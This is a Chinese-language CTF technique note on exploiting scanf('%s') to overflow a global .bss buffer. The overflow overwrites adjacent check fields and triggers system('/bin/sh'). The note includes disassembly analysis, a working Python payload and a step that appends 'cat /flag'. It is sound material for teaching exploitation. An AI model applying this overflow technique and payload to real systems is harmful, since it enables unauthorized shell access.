---
id: scanf-s-global-buffer-adjacent-check-field
name: scanf("%s") 不截断 NUL：全局缓冲区越界写相邻检查字段触发后门
description: scanf("%s") 只以空白终止、NUL 可写入；溢出目标是 .bss 全局缓冲区时按符号大小算字段偏移覆盖相邻检查变量，而非栈返回地址
tags: [pwn, reverse, harvested]
stage: search
domain: [pwn, reverse]
phase: expert
source: harvested
imported_at: 2026-12-04
---

# scanf("%s") 不截断 NUL：全局缓冲区越界写相邻检查字段触发后门

## 触发信号
- 反汇编里 `call __isoc99_scanf@plt`，格式串是裸 `"%s"`（无宽度），目标不是 `[ebp-x]` 而是 `lea eax,[ebx+imm]` / `lea eax,[rip+imm]` 这类**全局地址**。
- `objdump -t` 能看到一个较大的 `.bss` 全局对象（如 `g O .bss 0000003c var`），而 main 开头有 `mov dword ptr [eax+0x34],0` / `[eax+0x38],0` 这类**对同一全局对象内部偏移的清零**。
- 之后是 `or`/`xor` + `test` + `jne` 的复合条件，命中分支里 `call system@plt`，参数是 `/bin/sh` 或 `cat /flag`。
- 团队按「栈溢出 → 覆盖 saved rbp/EIP → ret2win」推进，反复调偏移（52/56/60）都失败，并把失败归因为「`scanf("%s")` 被 NUL 截断」。

## 步骤
1. **先判定溢出目标是栈还是全局**。看 `scanf` 的第二个参数来源：`lea eax,[ebx+96]`（PIE 下 ebx=GOT 基址）或 `lea rax,[rip+imm]` → 全局；`lea rax,[rbp-0x30]` → 栈。全局目标时**没有 saved rbp/EIP 可覆盖**，偏移公式完全不同，别套栈模板。
2. **用符号表拿全局对象的确切地址与大小**：
   ```
   objdump -t attachment.bin | grep -E ' \.bss| var'
   # 00004060 g O .bss 0000003c var   → 基址 0x4060，长度 0x3c
   ```
   再用 `objdump -h` 确认 `.bss` 段范围（如 `addr 0x4040 size 0x5c`），保证 `基址+长度` 不越段。
3. **从反汇编读出检查字段的偏移**：`mov dword ptr [eax+52],0` / `[eax+56],0` 说明检查字段在 `var+0x34`、`var+0x38`，且被清零 → 缓冲区有效区就是 `var+0x00 .. var+0x33`（52 字节）。
4. **解码复合条件，别只看第一个分支**：
   ```
   12e5: mov edx,[eax+56]   ; B
   12e8: mov eax,[eax+52]   ; A
   12eb: or  eax,edx ; test ; jne  → (A|B)==0 走「只打印提示」
   132a: xor eax,17  ; or eax,edx ; test ; jne → ((A^0x11)|B)==0 才 system("/bin/sh")
   ```
   即需 **A == 0x11 且 B == 0**。`xor imm` 的立即数就是目标值，`or` 保证另一字段必须为 0。
5. **payload = 52 字节填充 + p32(0x11) + p32(0x00)**，并做三重自检：
   ```python
   import struct
   p32=lambda x: struct.pack('<I',x)
   pl = b'A'*52 + p32(0x11) + p32(0x00)
   assert len(pl)==60
   assert struct.unpack('<I',pl[52:56])[0]==0x11 and struct.unpack('<I',pl[56:60])[0]==0
   assert not any(c in b' \t\n\r\v\f' for c in pl)   # 无空白 → %s 不会提前停
   ```
6. **投递时把命令接在同一行**（`system("/bin/sh")` 起的是非交互 shell，一次投递省往返）：
   `payload + b'\n' + b'cat /flag\n'`。回显里会出现 `/bin/sh: 1: AAAA...: not found` 这类噪声——那是 shell 把残留填充当命令执行，**属正常**，真输出在其后。

## 证据
- `objdump -t`：`00004060 g O .bss 0000003c var`；`objdump -h`：`.bss addr 0x4040 size 0x5c`。
- main 反汇编：`129b: lea eax,[ebx+96]`（ebx=0x4000 → 0x4060）、`12a1/12a8` 清零 `[eax+52]/[eax+56]`、`12d7: call scanf@plt`（格式串 `0x201a="%s"`）、`132a: xor eax,17`、`133d: call system@plt`（参数 `0x203d="/bin/sh"`，已用 section 映射读字节确认）。
- payload 自检：`pl[52:56]=11000000`、`pl[56:60]=00000000`，`b'\x00' in pl == True` 且无空白字符。
- 远程实测：投递后 `id` 返回 `uid=1000(ctf)`，`ls -la /` 见 `flag` 文件，`cat /flag` 输出 flag。

## 坑
- **`scanf("%s")` 不以 NUL 终止**：它只在空白（空格/Tab/换行/`\v\f\r`）处停止，`\x00` 会被原样写入缓冲区。把失败归因为「NUL 截断」会让人去构造纯可打印 payload，白耗预算。真正的判据是「payload 里有没有空白字节」。
- **全局缓冲区溢出没有返回地址可覆盖**：偏移是「全局对象内部字段偏移」，不是「缓冲区大小 + 8」。用栈模板算出的 52/56 恰好等于字段偏移只是巧合，别据此认为在打栈。
- **别忽略第一个分支**：`(A|B)==0` 分支会正常打印提示并 `jmp` 到结尾，看起来「程序没崩、也没 shell」，极易被误判为「payload 没生效」。必须读第二个 `xor` 分支的立即数。
- **`system("/bin/sh")` 非交互**：不接命令就只拿到一个等待输入的 shell，`send_input` 会看起来「无输出」。把 `cat /flag` 拼在同一行投递。
